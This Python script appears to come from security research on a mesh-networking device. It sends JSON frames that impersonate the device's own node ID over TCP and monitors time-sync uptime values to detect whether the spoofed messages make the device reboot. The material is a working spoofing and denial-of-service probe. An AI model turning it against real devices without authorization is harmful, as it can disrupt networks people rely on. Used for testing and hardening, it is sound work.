#!/usr/bin/env python3
"""
impersonation_test.py - Phase 13: careful re-test of device-nodeId impersonation.

Previous observation: sending messages with from=device's own nodeId
(0x517B4D63) appeared to cause a device reboot (t0 reset in time sync).

This test sends impersonated messages ONE AT A TIME with long waits,
monitoring device uptime (t1/t2 in time sync) to detect reboots.

Usage:
  python impersonation_test.py --log captures/impersonation
"""

import json
import os
import socket
import time
from datetime import datetime

HOST = "10.77.99.1"
PORT = 5555

TIME_SYNC = 4
NODE_SYNC_REQUEST = 5
NODE_SYNC_REPLY = 6
BROADCAST = 8
SINGLE = 9

DEVICE_NODE_ID = 1367035235  # 0x517B4D63
OUR_NODE_ID = 0x1234B001


class ImpersonationTest:
    def __init__(self, log_dir):
        self.log_dir = log_dir
        os.makedirs(log_dir, exist_ok=True)
        self.logfile = open(os.path.join(log_dir, "test.log"), "a", buffering=1)
        self.sock = None
        self.running = True
        self.last_t1 = None

    def log(self, msg):
        line = f"{datetime.now().strftime('%H:%M:%S.%f')[:-3]} {msg}"
        print(line, flush=True)
        self.logfile.write(line + "\n")

    def connect(self):
        self.sock = socket.socket(socket.AF_INET, socket.SOCK_STREAM)
        self.sock.setsockopt(socket.IPPROTO_TCP, socket.TCP_NODELAY, 1)
        self.sock.settimeout(0.5)
        self.sock.connect((HOST, PORT))
        self.log(f"connected as 0x{OUR_NODE_ID:08X}")

    def send(self, obj):
        data = json.dumps(obj, separators=(",", ":")).encode() + b"\x00"
        self.sock.sendall(data)
        self.log(f"SEND: {data!r}")

    def drain(self, wait):
        end = time.time() + wait
        got = []
        buf = b""
        while time.time() < end:
            try:
                chunk = self.sock.recv(4096)
                if not chunk:
                    self.log("connection closed by peer")
                    break
                buf += chunk
                while b"\x00" in buf:
                    frame, buf = buf.split(b"\x00", 1)
                    try:
                        obj = json.loads(frame.decode("utf-8", "replace"))
                    except Exception:
                        continue
                    got.append(obj)
                    self.log(f"RECV: {frame!r}")
                    self.handle(obj)
            except socket.timeout:
                continue
            except OSError as e:
                self.log(f"socket error: {e}")
                break
        return got

    def handle(self, obj):
        t = obj.get("type")
        if t == NODE_SYNC_REQUEST:
            self.send({"nodeId": OUR_NODE_ID, "type": NODE_SYNC_REPLY,
                       "dest": obj.get("from", 0), "from": OUR_NODE_ID})
        elif t == TIME_SYNC:
            msg = obj.get("msg", {})
            if isinstance(msg, dict) and msg.get("type") == 0:
                self.send({"type": TIME_SYNC, "dest": obj.get("from", 0),
                           "from": OUR_NODE_ID,
                           "msg": {"type": 1, "t0": int(time.monotonic() * 1e6) & 0xFFFFFFFF}})
            elif isinstance(msg, dict) and msg.get("type") == 2:
                t1 = msg.get("t1", 0)
                if self.last_t1 is not None:
                    # forward delta in uint32 space: ~60s between syncs normally,
                    # continuous across the 4295s micros wrap; a reboot or a
                    # multi-minute gap lands outside this window
                    delta = (t1 - self.last_t1) & 0xFFFFFFFF
                    if not (1_000_000 <= delta <= 300_000_000):
                        self.log(f"*** t1 anomaly: {self.last_t1} -> {t1} "
                                 f"(delta={delta}) reboot or gap?")
                self.last_t1 = t1

    def test(self, label, obj):
        self.log(f"=== TEST: {label} ===")
        self.send(obj)
        got = self.drain(8)
        self.log(f"  responses: {len(got)}")
        # wait for next time sync to check uptime
        self.drain(65)

    def run(self):
        self.connect()
        self.log("waiting for registration...")
        self.drain(15)

        # Test 1: broadcast with from=device nodeId (impersonation)
        self.test("broadcast from=device S3",
                  {"type": BROADCAST, "dest": 0, "from": DEVICE_NODE_ID, "msg": "S3\r"})

        # Test 2: SINGLE with from=device nodeId
        self.test("single from=device M1",
                  {"type": SINGLE, "dest": DEVICE_NODE_ID, "from": DEVICE_NODE_ID, "msg": "M1\r"})

        # Test 3: node sync with device nodeId
        self.test("node sync as device",
                  {"nodeId": DEVICE_NODE_ID, "type": NODE_SYNC_REPLY,
                   "dest": DEVICE_NODE_ID, "from": DEVICE_NODE_ID})

        # Test 4: time sync with device nodeId
        self.test("time sync as device",
                  {"type": TIME_SYNC, "dest": DEVICE_NODE_ID, "from": DEVICE_NODE_ID,
                   "msg": {"type": 1, "t0": int(time.monotonic() * 1e6) & 0xFFFFFFFF}})

        self.log("=== DONE ===")


if __name__ == "__main__":
    t = ImpersonationTest("captures/impersonation")
    t.run()
